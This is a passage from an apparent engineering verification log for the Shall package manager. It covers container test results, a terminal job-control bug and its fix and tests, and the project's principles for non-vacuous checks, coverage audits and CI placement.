`~/.rustup/toolchains/stable` but needs `LD_LIBRARY_PATH` pointing at zlib, and the suite needs
`NPM_CONFIG_PREFIX` set, because npm's built-in prefix on this host is a read-only nix store
path, so npm fails with `ENOENT` before it ever looks at the package name.

**The container harness, run 2026-10-31/11-01, and what it found.** `podman` was built from
nixpkgs and put behind a `docker` shim, so `docker/integration/run.sh` runs unchanged — this host
has no container runtime of its own, which is the one thing that had made the matrix unavailable.
`DISTROS=ubuntu`: **391 pass, 0 fail, 5 soft**, `ubuntu (apt): PASS`. `DISTROS=arch`: **402
pass, 0 fail, 6 soft**, `arch (pacman): PASS`. `DISTROS=tools`: **470 pass, 0 fail, 8 soft**,
`tools (apt): PASS` — the image whose whole reason to exist is a real install → list → remove
for the ecosystem managers, so its green is the widest lifecycle coverage of the three.

The softs are the known self-declining ones — `appimage` without FUSE, the multi-GB `flatpak`,
the PEP 668 `pip`, the source-built `stack`, the URL-only `web`, the volume-group restore on an
image that has no volume group, a crash kill outside its transaction window, and on arch a
fixture whose unprivileged user cannot sudo even outside Shall — each printing why. Two are
worth naming: a `go` canary already resolved to a baked toolchain's `PATH`, so the removal check
compared against that rather than absence; and the `tools` image's own bake list wanted `code`
and the store no longer carries it, which the image reports as a soft instead of hiding.

**Two things the run changed beyond the verb.** First, the harness's own call sites: `install`
and `uninstall` appear inside `sh -c` strings and heredocs as well as as `lx` words, and three
of those survived the first sweep — section 16f's one-run-two-operations check and the sudo
cleanup among them. They are `apply … --delete` now, found by grepping the *inside* of quoted
strings rather than the call sites, which is the shape of miss a verb rename keeps producing.
Second, `--help across the surface` fell 61 → 60 in all eleven host classes, and that is the
section's count being *derived* from `shall --help` rather than a check going missing:
`install` + `uninstall` → `apply`, and the saved-plan `apply` → `execute`, so 61 − 2 + 1. The
floor line is lowered with that arithmetic in a comment beside it; the detector for a verb
disappearing on its own is `Command surface, executed` (70 in every class, unchanged), which
names its verbs instead of deriving them. The re-run is green on the ratchet: 26 sections at or
above the floor, `SIGKILL mid-transaction` the only short one and excused to its recorded 22.

**A defect this run found that is not `C7`'s to fix, recorded here rather than fixed quietly.**
Section 16f went from seconds to five-minute stalls per manager call on this sandbox. **Five
minutes is the harness cutting it** (`TO="timeout 300"` in `run-in-container.sh`) and not a bound
Shall chose; Shall's own is `DEFAULT_COMMAND_IDLE_TIMEOUT_SECS = 900`, so the same freeze with the
shipped default is a fifteen-minute silence that then reports the command as one that went quiet.
The observation is a job-control stop, and it is measured rather than inferred: `apt install` sat in
state `T` with its work already done, `ps` reporting `pgid 10677 / tpgid 10676` — a group that
is **not** the foreground group of its controlling terminal — and a three-line probe that reads
`/dev/tty` from its own process group stops identically, while one that only *writes* does not
(`TOSTOP` is off by default). SIGTTIN on a background read is the mechanism, then, and it is
reachable from both directions the code arranges: `RawExecutor` sets `command.process_group(0)`
so `Stopping` can signal the tree, and it hands an interactive run Shall's terminal as stdin; on
this image sudo's `Defaults use_pty` interposes a second pty with its own foreground group. **Which
of the two produced the mismatch is not settled** — both would, they are one line each in the
same spawn — and that is why the fix is the owner's call rather than this change's: every
candidate changes what a user sees, either by not inheriting the terminal for a mutation or by
making the child the foreground group it reads from. It is rare in the harness because most
manager reads never touch the tty, which is why both earlier full runs passed straight through
the section.

**Filed as `#132`, and it is worse than the container showed.** `shall run -- sh -c 'read -r x; …'`
fingered a line and never came back: the child sat in state `T` with its own `PGID` and the pty's
foreground group somebody else's, which is the same stop with no sudo, no container and no
manager in the way. So every path the comments call "the terminal-handoff door" — `shall run`, the
ephemeral `shall shell`, `$EDITOR` from `setup`, `cargo install` from `self-upgrade` — has been
dead for anything that reads a keypress since `83b06c11` (2026-08-24) put all three spawn sites
in their own group for tree-kill. The suite never saw it because no test gives a child a
controlling terminal and makes it read; a pipe read is an EOF.

**Fixed 2026-11-01 as `U72`** — rule in `II.71`, reason in `V.221`, register entry and sibling
sweep in `decisions.md`. One rule with two halves, because the open question above was really
"does the child own the terminal or not", and the two families answer it differently for a
reason: a child that *is given* the terminal becomes its **foreground group** for as long as it
runs (`tcsetpgrp` under a blocked `SIGTTOU`, `SIGCONT` after the handover to close the race with
the child's first read, restored by a `Drop`, all in `supervise.rs` beside `Stopping`), and a
child that is *not* given the terminal is given none — a mutation's stdin is closed, where the
same read is an EOF instead of 900 seconds of silence reported as a command that went quiet.
`sudo -v` stays the one prompt and the one child in Shall's own group, with a comment saying
why, because grouping it is the tidy-up that would re-break it. `Sandbox::run` was checked and
left alone: it inherits stdio and leads no group, so a confined `shall run` was never affected.

**The tests, watched failing first.** `tests/e2e/pty_tests.rs` already drove the built binary
under `script -qec`; it had never *typed at it*. Two checks added there: `shall run -- sh -c
'read -r x; echo GOT:$x'` with a line written to the pty (before: exit 124 after the 20s bound,
no `GOT:hello`; after: the line arrives), and a mutation on a stub `cargo:` — chosen because it
needs no privilege, so the check is about the terminal and not about the host's sudo rules —
whose stub logs whether its stdin is a terminal (before: `TTY`; after: `NOTTY` and an EOF).

## IV.1 What a check has to be (V.57)

**Every proof above is a proof against a machine, not against a mock.** Each of the four named
ubuntu proofs is an assertion with a number or a name in it — the adopted count is *compared*,
not printed; the mass-removal refusal and the `purge-undeclared` ratio each run in the state that
makes them meaningful (the ratio check on an **unadopted** machine, which means before `adopt`,
not after) and assert *which* rule refused, because a `nok` that accepts any non-zero exit
accepts a panic and an unknown flag just as happily.

**A check that cannot fail is worse than a missing check**, because a missing one is visible in
the count and a vacuous one reports as coverage. Three rules follow, and each exists because
this harness has broken all three:

- **Grep for something only the right answer contains.** `shall` matches the config path, the
  binary name and half the error messages; `shall:` matches a manifest line.
- **A negative assertion runs in a fresh `sh`.** The shell caches where it found a name and
  keeps answering after the file is deleted.
- **A toggle that is declared must be read.** `SMOKE_ONLY` was declared in three places and read
  in none; so was `FAST`. A run that quietly tests less than another and prints the same "OK" is
  the failure this harness exists to catch.

**A coverage audit closes the set.** The harness enumerates every `[READY]` backend from
`doctor` and every subcommand, and **hard-fails on any that no real lifecycle and no plan-smoke
touched** — outside a named exempt set. This is what makes a backend added next year fail the
audit until it is covered, and it is the only mechanism that can: a fixed list of checks cannot
notice what is missing from it.

**And the audit accepts a plan-smoke, so it needs a second floor** *(owner ruling, 2026-07-28 —
Q12)*. "Every backend got a lifecycle **or** a plan-smoke" is satisfied by a run that did almost
no real lifecycles. Measured on a clean Windows sweep with nothing broken: `4 real lifecycle,
12 install-attempted, 44 plan-smoked`, `PASS` — four, because 8 of 15 canaries were already
installed on that host and the harness refuses, correctly, to remove software the user already
had. The better-used the machine, the less the gate tests, and it says the same word either way.

So both harnesses carry a **ratchet on the real-lifecycle count**, keyed by host class
(`<harness>-<os>[-<distro>]-<ci|local>`), recorded in `scripts/lifecycle-floor.txt`. It may
rise; a run that falls below the recorded number fails. Not a fixed threshold: the honest number
varies by host, so any number picked once is red on somebody's machine and blind on somebody
else's, and both endings are a line people stop reading. A ratchet needs no guess, and the only
way to make it green dishonestly is to edit a committed number, which is visible in a diff.

**An image tests what it claims or drops the claim.** The `tools` image exists to give the
ecosystem managers — composer, opam, luarocks, nimble, cabal, stack, mix, helm, krew, pixi,
spack, go, dotnet, pub — a real install → list → remove against the real manager. Until it does,
it is the `ubuntu` image with a longer build, and saying otherwise in a Dockerfile header is the
same lie as a check that cannot fail.

## IV.2 Where it runs

**The hermetic gates and the fast half of the matrix run in CI, on every change.** `cargo build`,
`cargo test`, `cargo clippy -D warnings`, and the **ubuntu, fedora, alpine, arch, opensuse and
void** images — six, not the three this line named until 2026-08-14. `zypper` and `xbps` were put
in the fast matrix rather than the nightly one deliberately, and the reason generalises: *an image
that runs only when someone remembers it closes nothing.* The slow ones — `tools`, `gentoo`, and
the macOS and Windows native sweeps — run nightly and on dispatch, because a 40-minute image
gating every push is a gate people learn to skip, and one that runs only when somebody presses a
button is coverage nobody consults (0b).

**Verification that only ever ran by hand on one machine is a claim, not a gate.** Every green
number in Part VII was produced through WSL on the owner's box; nothing made those runs
repeatable and nothing would have noticed them going red. That is how a harness comes to declare
`FAST` in three places and read it in none for a whole session.

---
